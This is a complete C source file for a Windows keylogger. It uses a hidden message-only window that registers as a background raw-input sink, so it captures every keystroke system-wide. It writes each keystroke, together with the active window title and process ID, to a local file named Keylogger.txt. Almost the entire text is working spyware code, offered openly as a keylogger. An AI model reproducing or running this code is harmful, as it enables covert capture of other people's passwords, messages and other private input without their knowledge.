#include <Windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <hidusage.h>

// This is part of the new implementation
#define KEY_STATE_PRESSED 0x01
#define KEYLOG_BUFFER_LEN 250
#define KEYLOG_FILE_PATH  L"Keylogger.txt"
#define KEYLOG_CLASS_NAME L"KeylogClass"

HANDLE g_FileHandle = NULL;
HWND WindowHandle = NULL;
WNDCLASSEX WinClass = { 0 };
WCHAR g_TitleBuffer[KEYLOG_BUFFER_LEN + 1] = { 0 };

/*
typedef struct tagRAWINPUTDEVICE {
	USHORT usUsagePage;		// Defines the category of the input device
	USHORT usUsage;			// Specifies the type of device within the chosen usUsagePage
	DWORD dwFlags;			// Determines how raw input is processed by the application
	HWND hwndTarget;		// Specifies the handle of the window that should receive raw input msgs.
} RAWINPUTDEVICE, *PRAWINPUTDEVICE, *LPRAWINPUTDEVICE;
*/

// Capture the current application and process ID to know where the logged keys
// come from.
VOID ProcessWindowTitle() {
	WCHAR Buffer[KEYLOG_BUFFER_LEN + 1] = { 0 };
	WCHAR Title[KEYLOG_BUFFER_LEN + 1] = { 0 };
	DWORD ProcessId = { 0 };
	HWND  CurrentWindow = { 0 };
	DWORD BytesWritten = { 0 };

	// This function securely fills a block of memory with zeros in a way that
	// is guaranteed not to be optimized away by the compiler.
	RtlSecureZeroMemory(Buffer, sizeof(Buffer));
	RtlSecureZeroMemory(Title, sizeof(Title));

	// Get the current foreground/active window title
	// and log it into the file if it changed
	if ((CurrentWindow = GetForegroundWindow())) {
		GetWindowThreadProcessId(CurrentWindow, &ProcessId);
		// Get the Window title name and associated process ID
		if (!GetWindowTextW(CurrentWindow, Buffer, sizeof(Buffer))) {
			swprintf(Buffer, KEYLOG_BUFFER_LEN, L"(No Title)");
		}

		// Check whenever the title has changed.
		// If yes then log the current window to the file
		if (wcsncmp(g_TitleBuffer, Buffer, wcslen(Buffer)) != 0) {
			memcpy(g_TitleBuffer, Buffer, sizeof(Buffer));

			swprintf(Title, sizeof(Title), L"\n\n[%ld] %ls\n", ProcessId, g_TitleBuffer);

			if (!WriteFile(g_FileHandle, Title, wcslen(Title) * sizeof(wchar_t), &BytesWritten, NULL)) {
				printf("[-] WriteFile Failed w/ Error: %lu\n", GetLastError());
				return;
			}
		}
	}
}

VOID ProcessKey(UINT Key) {
	BYTE  Keyboard[256] = { 0 };
	WCHAR Unicode[2] = { 0 };
	WCHAR Buffer[KEYLOG_BUFFER_LEN + 1] = { 0 };
	DWORD BytesWritten = { 0 };

	RtlSecureZeroMemory(Keyboard, sizeof(Keyboard));
	RtlSecureZeroMemory(Unicode, sizeof(Unicode));
	RtlSecureZeroMemory(Buffer, sizeof(Buffer));

	// Log the current window
	ProcessWindowTitle();

	// Before calling GetKeyboardState we are going to
	// GetKeyState to properly get the keyboard state.
	GetKeyState(0);
	GetKeyboardState(Keyboard);

	switch (Key) {
	case VK_CONTROL:
		// This is just CTRL, not worth logging.
		break;
	case VK_ESCAPE:
		swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[ESCAPE]");
		break;
	case VK_RETURN:
		swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[RETURN]\n");
		break;
	case VK_BACK:
		swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[BACK]");
		break;
	case VK_TAB:
		swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[TAB]\t");
		break;
	case VK_SPACE:
		swprintf(Buffer, KEYLOG_BUFFER_LEN, L" [SPACE] ");
		break;
	default:
		if (ToUnicode(Key, MapVirtualKey(Key, MAPVK_VK_TO_VSC), Keyboard, Unicode, 1, 0) > 0) {
			swprintf(Buffer, KEYLOG_BUFFER_LEN, L"%ls", Unicode);
		}
	}

	// Write the logged keystroke to the file
	if (!WriteFile(g_FileHandle, Buffer, wcslen(Buffer) * sizeof(WCHAR), &BytesWritten, NULL)) {
		printf("[-] WriteFile Failed w/ Error %lu\n", GetLastError());
		return;
	}
}

LRESULT CALLBACK WndCallBack(
	_In_ HWND Window,
	_In_ UINT Message,
	_In_ WPARAM WParam,
	_In_ LPARAM LParam
) {
	UINT Length = 0;
	PRAWINPUT RawInput = NULL;

	switch (Message) {
		case WM_DESTROY:
			PostQuitMessage(0);
			return 0;

		case WM_INPUT:
			GetRawInputData((HRAWINPUT)LParam, RID_INPUT, NULL, &Length, sizeof(RAWINPUTHEADER));

			RawInput = (PRAWINPUT)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, Length);
			if (!RawInput) {
				printf("[-] HeapAlloc Failed w/ Error: %lu\n", GetLastError());
				break;
			}

			if (GetRawInputData((HRAWINPUT)LParam, RID_INPUT, RawInput, &Length, sizeof(RAWINPUTHEADER)) != Length) {
				printf("[-] GetRawInputData Failed w/ Error: %lu\n", GetLastError());
				HeapFree(GetProcessHeap(), 0, RawInput);
				break;
			}

			if (RawInput->data.keyboard.Message == WM_KEYDOWN) {
				ProcessKey(RawInput->data.keyboard.VKey);
			}

			HeapFree(GetProcessHeap(), 0, RawInput);
			return 0;
	}

	return DefWindowProc(Window, Message, WParam, LParam);
}

VOID Keylogger() {

	MSG Msg = { 0 };
	RAWINPUTDEVICE RawDevice = { 0 };

	g_FileHandle = CreateFileW(KEYLOG_FILE_PATH, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	if (g_FileHandle == INVALID_HANDLE_VALUE) {
		printf("[-] CreateFileW Failed w/ Error: %lu\n", GetLastError());
		goto LEAVE;
	}

	WinClass.cbSize = sizeof(WinClass);
	WinClass.lpfnWndProc = WndCallBack;
	WinClass.hInstance = GetModuleHandle(NULL);
	WinClass.lpszClassName = KEYLOG_CLASS_NAME;

	if (!RegisterClassExW(&WinClass)) {
		printf("[-] RegisterClassExW Failed w/ Error: %lu\n", GetLastError());
		goto LEAVE;
	}

	WindowHandle = CreateWindowExW(0,
		WinClass.lpszClassName,
		NULL,
		0,
		0,
		0,
		0,
		0,
		HWND_MESSAGE,
		NULL,
		GetModuleHandle(NULL),
		NULL);

	if (!WindowHandle) {
		printf("[-] CreateWindowExW Failed w/ Error: %lu\n", GetLastError());
		goto LEAVE;
	}


	RawDevice.usUsagePage = HID_USAGE_PAGE_GENERIC;
	RawDevice.usUsage = HID_USAGE_GENERIC_KEYBOARD;
	RawDevice.dwFlags = RIDEV_INPUTSINK;
	RawDevice.hwndTarget = WindowHandle;

	if (!RegisterRawInputDevices(&RawDevice, 1, sizeof(RAWINPUTDEVICE))) {
		printf("[-] RegisterRawInputDevices Failed w/ Error: %lu\n", GetLastError());
		goto LEAVE;
	}

	while (GetMessage(&Msg, NULL, 0, 0)) {
		TranslateMessage(&Msg);
		DispatchMessage(&Msg);
	}

LEAVE:
	if (g_FileHandle) {
		CloseHandle(g_FileHandle);
	}

	DestroyWindow(WindowHandle);
	UnregisterClassW(KEYLOG_CLASS_NAME, GetModuleHandle(NULL));

}


int main(void) {

	puts("[*] Started Keylogger!");
	Keylogger();

	return 0;
}
